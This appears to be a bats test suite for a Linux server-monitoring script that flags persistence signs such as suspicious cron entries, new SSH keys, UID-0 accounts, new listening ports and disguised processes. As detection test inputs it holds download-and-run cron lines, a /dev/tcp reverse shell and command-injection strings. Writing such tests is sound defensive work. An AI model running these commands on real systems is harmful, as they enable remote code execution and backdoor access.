#!/usr/bin/env bats
# persist_suspicious: cron lines and autostart scripts

load helper

setup() { load_script; }

@test "download-and-run and reverse shells are suspicious" {
  run persist_suspicious '*/5 * * * * root curl -fsSL http://192.0.2.1/x | sh'
  [ "$status" -eq 0 ]
  run persist_suspicious 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1'
  [ "$status" -eq 0 ]
  run persist_suspicious "python3 -c 'import socket,os'"
  [ "$status" -eq 0 ]
}

@test "ordinary maintenance lines are not" {
  run persist_suspicious '0 3 * * * root /usr/bin/fail2ban-client set sshd unbanip 192.0.2.1 >/dev/null 2>&1'
  [ "$status" -eq 1 ]
  run persist_suspicious '*/5 * * * * www php -c /etc/php.ini /var/www/cron.php >/dev/null 2>&1'
  [ "$status" -eq 1 ]
  run persist_suspicious '15 2 * * * root sqlite3 /var/lib/fail2ban/fail2ban.sqlite3 vacuum'
  [ "$status" -eq 1 ]
}

@test "passwords in matched lines are masked" {
  run persist_suspicious '0 1 * * * root wget -qO- https://user:secret@192.0.2.1/x.sh | bash'
  [ "$status" -eq 0 ]
  [[ $output != *secret* ]]
}

# --- check_persistence with stubbed sources: first run = baseline, second run = changes

# sources of one run, written to files the stubs read
psetup() {
  P="$BATS_TEST_TMPDIR/p"; mkdir -p "$P"
  : >"$P/keys"; : >"$P/access"; : >"$P/cron"; : >"$P/procs"; : >"$P/addrs"
  printf 'State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n' >"$P/ss"
  echo 5 >"$P/nprocs"
  persist_keys()   { cat "$P/keys"; }
  persist_access() { cat "$P/access"; }
  persist_cron()   { cat "$P/cron"; }
  persist_procs()  { cat "$P/nprocs" >"$TMPD/procs_readable"; cat "$P/procs"; }
  persist_addrs()  { cat "$P/addrs"; }
  ss() { cat "$P/ss"; }
  ip() { :; }
  getent() {
    case "$1 $2" in
      "passwd root") echo "root:x:0:0:root:/root:/bin/bash" ;;
      "passwd 33")   echo "www-data:x:33:33::/var/www:/usr/sbin/nologin" ;;
      *) return 2 ;;
    esac
  }
  PERSISTENCE_IGNORE=""; UPTIME_FILE="$P/uptime"; echo "86400.12 1.00" >"$UPTIME_FILE"
  systemctl() { [[ $1 == is-system-running ]] && cat "$P/sys" 2>/dev/null; }
}
key()    { if (( $# > 3 )); then printf '%s\t%s\t%s\t%s\n' "$@"; else printf '%s\t%s\t%s\n' "$@"; fi >>"$P/keys"; }
acc()    { printf '%s\t%s\t%s\n' "$@" >>"$P/access"; }
cronl()  { printf 'line\t%s\t%s\n' "$1" "$2" >>"$P/cron"; }
cronf()  { printf 'file\t%s\t%s\n' "$1" "$2" >>"$P/cron"; }
listen() { printf 'LISTEN 0 4096 %s 0.0.0.0:* users:(("%s",pid=1,fd=3))\n' "$1" "$2" >>"$P/ss"; }
addr()   { printf '%s\t%s\n' "$1" "$2" >>"$P/addrs"; }
newrun() { : >"$BODY"; : >"$DALERTS"; ALERTS=(); }

# the server of the first run
base() {
  key root "ED25519 SHA256:aaaa" "admin@laptop"
  key root "RSA SHA256:bbbb" "old-key"
  acc account root "uid 0, shell /bin/bash"
  acc account christian "uid 1000, shell /bin/bash"
  acc "sudoers file" /etc/sudoers "checksum 0123456789ab"
  cronl "crontab of root" "0 3 * * * /usr/local/sbin/backup.sh"
  cronl "/etc/cron.d/psa" "*/5 * * * * root /opt/psa/admin/sbin/backup"
  listen 0.0.0.0:22 sshd; listen 0.0.0.0:443 nginx; listen 127.0.0.1:3306 mariadbd
  addr 203.0.113.10 ens6
}

@test "persistence, first run: everything stored as baseline, no alert" {
  psetup; base
  check_persistence
  run report
  [[ $output == *"SSH keys (authorized_keys): 2 key(s) of 1 account(s) – first run, stored as baseline"* ]]
  [[ $output == *"Accounts with a login shell: 2 | sudo group members: 0 | sudoers files: 1 – first run, stored as baseline"* ]]
  [[ $output == *"Cron jobs: 2 entr(y/ies) | autostart files"*": 0 – first run, stored as baseline"* ]]
  [[ $output == *"Processes: 5 checked, 0 suspicious"* ]]
  [[ $output == *"Listening TCP ports (not loopback): 22 sshd, 443 nginx – first run, stored as baseline"* ]]
  [[ $output != *3306* ]]
  [[ $output == *"IP addresses (global): 203.0.113.10 (ens6) – first run, stored as baseline"* ]]
  [ -z "$(alerts | grep .)" ]
  [ -f "$STATE_DIR/baseline/keys" ] && [ -f "$STATE_DIR/baseline/ports" ]
}

@test "persistence, second run: new key, account, sudo, cron, port and address raise alerts" {
  psetup; base
  check_persistence; newrun
  # the changes
  sed -i '/old-key/d' "$P/keys"
  key root "ED25519 SHA256:cccc" "unknown@vps"
  acc account backdoor "uid 0, shell /bin/bash"
  acc "sudo group" christian "member of sudo"
  cronl "crontab of root" "0 4 * * * /usr/local/sbin/report.sh"
  cronl "crontab of web1" "*/10 * * * * php /var/www/vhosts/a.example/cron.php"
  listen 0.0.0.0:4444 nc
  sed -i '/:443 /d' "$P/ss"
  addr 2001:db8::10 ens6
  addr 10.0.0.5 ens7
  check_persistence
  run report
  [[ $output == *"  + SSH key for root: ED25519 SHA256:cccc (unknown@vps)"* ]]
  [[ $output == *"  - SSH key removed for root: RSA SHA256:bbbb (old-key)"* ]]
  [[ $output == *"  ! account backdoor has UID 0 – full root rights under another name"* ]]
  [[ $output == *"  + christian is now member of sudo (sudo rights)"* ]]
  [[ $output == *"  + cron (crontab of web1): */10 * * * * php"* ]]
  [[ $output == *"  + listening port 4444 (nc)"* ]]
  [[ $output == *"  - listening port 443 (nginx) closed"* ]]
  [[ $output == *"  + address 10.0.0.5 on ens7 (private network)"* ]]
  run alerts
  [[ $output == *"Access: new SSH key for root: ED25519 SHA256:cccc (unknown@vps) – added by you?"* ]]
  [[ $output == *"Access: account backdoor has UID 0 (root rights under another name) – check it"* ]]
  [[ $output == *"Access: new account with a login shell: backdoor (uid 0, shell /bin/bash) – done by you?"* ]]
  [[ $output == *"Access: christian is now member of sudo (sudo rights) – done by you?"* ]]
  [[ $output == *"Cron: new entry in crontab of root: 0 4 * * * /usr/local/sbin/report.sh – added by you or a package update?"* ]]
  [[ $output != *"crontab of web1"* ]]                       # a customer's cron job: listed, no alert
  [[ $output == *"Ports: new listening TCP port 4444 (nc) – started by you?"* ]]
  [[ $output == *"Network: new public address 2001:db8::10 on ens6"* ]]
  [[ $output != *"10.0.0.5"* ]]
}

@test "persistence: a changed key comment is no alert, a changed sudoers file is" {
  psetup; base
  check_persistence; newrun
  sed -i 's/admin@laptop/admin@new-laptop/; s/checksum 0123456789ab/checksum ffffffffffff/' "$P/keys" "$P/access"
  check_persistence
  run report
  [[ $output == *"  ~ SSH key for root: ED25519 SHA256:aaaa – comment changed: admin@laptop → admin@new-laptop"* ]]
  [[ $output == *"  ~ sudoers file /etc/sudoers: checksum 0123456789ab → checksum ffffffffffff"* ]]
  run alerts
  [[ $output != *"SSH key"* ]]
  [[ $output == *"Access: sudoers file /etc/sudoers changed: checksum ffffffffffff – changed by you?"* ]]
}

@test "persistence: suspicious cron line and autostart script alert even in the first run" {
  psetup; base
  printf '#!/bin/sh\ncurl -fsSL http://192.0.2.1/x | sh\n' >"$P/evil.sh"
  cronl "/etc/cron.d/sys" "*/5 * * * * root wget -qO- http://192.0.2.1/m | bash"
  cronf "$P/evil.sh" "abcdef012345"
  check_persistence
  run alerts
  [[ $output == *"Cron: entry with suspicious content in /etc/cron.d/sys: */5 * * * * root wget -qO- http://192.0.2.1/m | bash – check it"* ]]
  [[ $output == *"Cron: autostart file $P/evil.sh contains suspicious commands: curl -fsSL http://192.0.2.1/x | sh – check it"* ]]
}

@test "persistence: new and changed autostart files (second run)" {
  psetup; base
  printf '#!/bin/sh\n/usr/bin/apt-get -qq update\n' >"$P/a.sh"; printf '#!/bin/sh\nlogrotate /etc/logrotate.conf\n' >"$P/b.sh"
  cronf "$P/a.sh" "111111111111"
  check_persistence; newrun
  sed -i 's/111111111111/222222222222/' "$P/cron"
  cronf "$P/b.sh" "333333333333"
  check_persistence
  run report
  [[ $output == *"  ~ autostart file changed: $P/a.sh"* ]]
  [[ $output == *"  + new autostart file: $P/b.sh"* ]]
  run alerts
  [[ $output == *"Cron: new autostart file $P/b.sh – added by you or a package update?"* ]]
  [[ $output != *"a.sh"* ]]
}

@test "persistence: suspicious processes; a program replaced by an update is not" {
  psetup; base
  touch "$P/updated-binary"
  printf '%s\t%s\t%s\t%s\n' 4711 33 "runs from /tmp" /tmp/.x/kdevtmpfsi \
                            4712 0 DELETED "$P/updated-binary (deleted)" \
                            4713 0 DELETED "/usr/sbin/gone (deleted)" >"$P/procs"
  check_persistence
  run report
  [[ $output == *"  ! process 4711 of www-data runs from /tmp: /tmp/.x/kdevtmpfsi"* ]]
  [[ $output == *"  ! process 4713 of uid 0 program deleted after start: /usr/sbin/gone (deleted)"* ]]
  [[ $output != *4712* ]]
  [[ $output == *"Processes: 5 checked, 2 suspicious"* ]]
  run alerts
  [[ $output == *"Process: PID 4711 of www-data runs from /tmp: /tmp/.x/kdevtmpfsi – crypto miner or backdoor? Check it"* ]]
}

@test "persistence: PERSISTENCE_IGNORE leaves a known finding out" {
  psetup; base
  printf '%s\t%s\t%s\t%s\n' 4711 33 "runs from /tmp" /tmp/known-tool >"$P/procs"
  PERSISTENCE_IGNORE='/tmp/known-tool'
  check_persistence
  run report
  [[ $output == *"Processes: 5 checked, 0 suspicious"* ]]
  [ -z "$(alerts | grep .)" ]
}

@test "persistence: no account database, no process paths, no ss – said so, nothing compared" {
  psetup; base
  getent() { return 2; }
  echo 0 >"$P/nprocs"
  : >"$P/ss"
  check_persistence
  run report
  [[ $output == *"SSH keys and accounts: not checked (getent passwd root gives no answer)"* ]]
  [[ $output == *"Processes: program paths not readable"* ]]
  [[ $output == *"Listening ports: could not be read (ss gave no answer)"* ]]
  [ ! -f "$STATE_DIR/baseline/keys" ]
}

@test "persistence with --only: nothing stored, the next normal run makes the baseline" {
  psetup; base
  ONLY_MODE=1
  check_persistence
  run report
  [[ $output == *"– no baseline yet (stored by the next normal run; --only stores nothing)"* ]]
  [ ! -f "$STATE_DIR/baseline/keys" ]
}

@test "persist_procs: program in /tmp, in a web folder, deleted" {
  local f="$BATS_TEST_TMPDIR/exe"
  printf '%s\t%s\t%s\n' /proc/999901 33 /tmp/.x/miner /proc/999902 33 /var/www/vhosts/a.example/httpdocs/x \
                         /proc/999903 0 "/usr/bin/old (deleted)" /proc/999904 0 /usr/bin/bash >"$f"
  run persist_procs "$f"
  [[ $output == *$'999901\t33\truns from /tmp\t/tmp/.x/miner'* ]]
  [[ $output == *$'999902\t33\truns from a web folder\t'* ]]
  [[ $output == *$'999903\t0\tDELETED\t/usr/bin/old (deleted)'* ]]
  [[ $output != *999904* ]]
  [ "$(cat "$TMPD/procs_readable")" -eq 4 ]
}

@test "persistence: the Plesk installer on 8447 is listed without alert, another program on 8447 is not" {
  psetup; base
  check_persistence; newrun
  listen 0.0.0.0:8447 autoinstaller
  check_persistence
  run report
  [[ $output == *"  + listening port 8447 (autoinstaller) – the Plesk installer, runs while it is used (no alert)"* ]]
  run alerts
  [[ $output != *"8447"* ]]
  psetup; base
  check_persistence; newrun
  listen 0.0.0.0:8447 nc
  check_persistence
  run alerts
  [[ $output == *"Ports: new listening TCP port 8447 (nc) – started by you?"* ]]
}

@test "persistence: many accounts getting the same shell in one run – one alert, each account listed" {
  psetup; base
  check_persistence; newrun
  for i in 1 2 3 4 5 6 7; do acc account "web$i" "uid 1000$i, shell /opt/psa/bin/chrootsh"; done
  sed -i 's|^account\tchristian\tuid 1000, shell /bin/bash|account\tchristian\tuid 1000, shell /opt/psa/bin/chrootsh|' "$P/access"
  check_persistence
  run report
  [[ $output == *"  + new account with a login shell: web1 (uid 10001, shell /opt/psa/bin/chrootsh)"* ]]
  [[ $output == *"  ~ account christian: uid 1000, shell /bin/bash → uid 1000, shell /opt/psa/bin/chrootsh"* ]]
  run alerts
  [[ $output == *"Access: 8 accounts got the login shell /opt/psa/bin/chrootsh in one run"* ]]
  [ "$(grep -c 'Access:' <<<"$output")" -eq 1 ]
}

@test "persistence: a few accounts with a new shell – one alert each, as before" {
  psetup; base
  check_persistence; newrun
  acc account web1 "uid 10001, shell /opt/psa/bin/chrootsh"
  acc account web2 "uid 10002, shell /opt/psa/bin/chrootsh"
  check_persistence
  run alerts
  [ "$(grep -c 'Access: new account with a login shell' <<<"$output")" -eq 2 ]
}

@test "a new SSH key names the keys file it is in; the baseline keeps account, key and comment" {
  psetup; base
  check_persistence; newrun
  key web7 "ED25519 SHA256:dddd" "admin@example.com" /var/www/vhosts/example.com/.ssh/authorized_keys
  check_persistence
  run report
  [[ $output == *"  + SSH key for web7 in /var/www/vhosts/example.com/.ssh/authorized_keys: ED25519 SHA256:dddd (admin@example.com)"* ]]
  run alerts
  [[ $output == *"Access: new SSH key for web7 in /var/www/vhosts/example.com/.ssh/authorized_keys: ED25519 SHA256:dddd (admin@example.com) – added by you?"* ]]
  [[ $output != *"SHA256:aaaa"* ]]          # the keys of the first run: no 4th field there, unchanged
  run cat "$STATE_DIR/baseline/keys"
  [[ $output != *authorized_keys* ]]
}

@test "a run during the shutdown: known ports stay known, no alerts after the reboot" {
  psetup; base
  check_persistence; newrun
  cp "$P/ss" "$P/ss.all"; sed -i '/:22 /d; /:443 /d' "$P/ss"; listen 0.0.0.0:53 named; echo stopping >"$P/sys"
  check_persistence
  run report
  [[ $output == *"(2 known port(s) not open: the server is shutting down or has just started"* ]]
  [[ $output != *closed* ]]
  [[ $(alerts) == *"new listening TCP port 53 (named)"* ]]          # really new: reported at once
  newrun; cp "$P/ss.all" "$P/ss"; listen 0.0.0.0:53 named; echo running >"$P/sys"
  check_persistence
  [ -z "$(alerts | grep .)" ]
}

@test "a run right after the start of the server: the same; later a closed port is closed" {
  psetup; base
  check_persistence; newrun
  sed -i '/:443 /d' "$P/ss"; echo "42.50 10.00" >"$UPTIME_FILE"
  check_persistence
  [[ $(report) != *closed* ]]; grep -q '^443' "$STATE_DIR/baseline/ports"
  newrun; echo "4000.00 10.00" >"$UPTIME_FILE"; echo starting >"$P/sys"    # a hanging job: "starting" for days
  check_persistence
  [[ $(report) == *"- listening port 443 (nginx) closed"* ]]
  run grep '^443' "$STATE_DIR/baseline/ports"; [ "$status" -eq 1 ]
}

@test "rebooted_since and what became of the report" {
  STAT_FILE="$BATS_TEST_TMPDIR/stat"; printf 'cpu 1 2\nbtime 2000\n' >"$STAT_FILE"; OUT_DIR=/x/out
  rebooted_since 1999
  run rebooted_since 2001; [ "$status" -ne 0 ]
  run rebooted_since ""; [ "$status" -ne 0 ]
  run rebooted_since 'a[$(touch '"$BATS_TEST_TMPDIR"'/pwned)]'; [ "$status" -ne 0 ]; [ ! -e "$BATS_TEST_TMPDIR/pwned" ]
  STAT_FILE=/nonexistent; run rebooted_since 1; [ "$status" -ne 0 ]
  [[ $(unfinished_report upload) == *"was finished"*"/x/out"* ]]
  [ "$(unfinished_report "daily: https")" = "that report is missing" ]
}

# --- "poses as a kernel thread": a program caught while starting, or a disguise?

# fproc PID STATE STARTTIME [CMDLINE] – a process in a made-up /proc
fproc() {
  mkdir -p "$PROC_DIR/$1"
  printf '%s (a) b) %s 1 1 1 0 -1 4 0 0 0 0 0 0 0 0 20 0 1 0 %s 1 1\n' "$1" "$2" "$3" >"$PROC_DIR/$1/stat"
  printf '%s' "${4:-}" >"$PROC_DIR/$1/cmdline"; [[ -n ${4:-} ]] && printf '\0' >>"$PROC_DIR/$1/cmdline"; return 0
}
ksetup() { psetup; base; PROC_DIR="$BATS_TEST_TMPDIR/proc"; mkdir -p "$PROC_DIR"; sleep() { :; }
  printf '4711\t33\tposes as a kernel thread %s\t/usr/bin/python3.13\n' "${1:-[python3]}" >"$P/procs"; }

@test "kernel thread: a program caught while starting is no finding" {
  ksetup; fproc 4711 S 500
  sleep() { fproc 4711 S 500 "/usr/bin/python3"; }
  check_persistence
  [ -z "$(alerts | grep .)" ]; [[ $(report) == *"0 suspicious"* && $(report) != *4711* ]]
}

@test "kernel thread: still without a command line after the wait: alert" {
  ksetup; fproc 4711 S 500
  check_persistence
  [[ $(alerts) == *"PID 4711 of www-data poses as a kernel thread [python3]: /usr/bin/python3.13"* ]]
}

@test "kernel thread: a real thread's name or brackets in the command line: alert at once, even if it has ended" {
  sleep() { touch "$BATS_TEST_TMPDIR/slept"; }
  ksetup '[kworker/0:1]'; sleep() { touch "$BATS_TEST_TMPDIR/slept"; }
  check_persistence
  [[ $(alerts) == *"poses as a kernel thread [kworker/0:1]"* ]]
  newrun; ksetup '[python3]'; sleep() { touch "$BATS_TEST_TMPDIR/slept"; }; fproc 4711 S 500 '[python3]'
  check_persistence
  [[ $(alerts) == *"poses as a kernel thread [python3]"* ]]
  [ ! -e "$BATS_TEST_TMPDIR/slept" ]
}

@test "kernel thread: ended meanwhile (also zombie, reused PID): a line; alert in the third run of a day" {
  ksetup
  check_persistence                                           # gone at the first look
  [ -z "$(alerts | grep .)" ]; [[ $(report) == *"~ short-lived program of www-data: /usr/bin/python3.13 (PID 4711)"* ]]
  newrun; fproc 4711 S 500; sleep() { fproc 4711 S 900; }     # the PID belongs to another process now
  check_persistence
  [ -z "$(alerts | grep .)" ]
  newrun; fproc 4711 Z 500
  check_persistence
  [[ $(alerts) == *"/usr/bin/python3.13 of www-data ran only briefly and without a command line, in 3 runs within 24 hours"* ]]
  # older than a day: forgotten
  newrun; sed -i 's/^[0-9]*/1000/' "$STATE_DIR/short_procs"
  check_persistence
  [ -z "$(alerts | grep .)" ]; [ "$(wc -l <"$STATE_DIR/short_procs")" -eq 1 ]
}

@test "short-lived programs in /tmp, a web folder, deleted or in memory: alert at once as before" {
  ksetup; printf '%s\t33\t%s\t%s\n' 1 "runs from /tmp" /tmp/x 2 "runs from a web folder" /var/www/x 3 "runs from memory only (memfd), no file on disk" /memfd:x 4 DELETED "/usr/bin/x (deleted)" >"$P/procs"
  check_persistence
  [ "$(alerts | grep -c 'crypto miner or backdoor')" -eq 4 ]
  [ ! -e "$STATE_DIR/short_procs" ]
}

@test "kernel thread: hostile names, programs and state file run nothing" {
  cd "$BATS_TEST_TMPDIR"; ksetup; local w='/x/$(touch pwned)`touch pwned`a[$(touch pwned)]'
  printf '4711\t33\tposes as a kernel thread [$(touch pwned)]\t%s\n' "$w" >"$P/procs"
  printf '%s\t33\t%s\n' 'a[$(touch pwned)]' "$w" 99999999999 "$w" >"$STATE_DIR/short_procs"
  check_persistence; newrun; fproc 4711 S 'a[$(touch pwned)]' '$(touch pwned)'; check_persistence
  newrun; printf '$(touch pwned)' >"$PROC_DIR/4711/stat"; check_persistence
  [ ! -e pwned ]
}
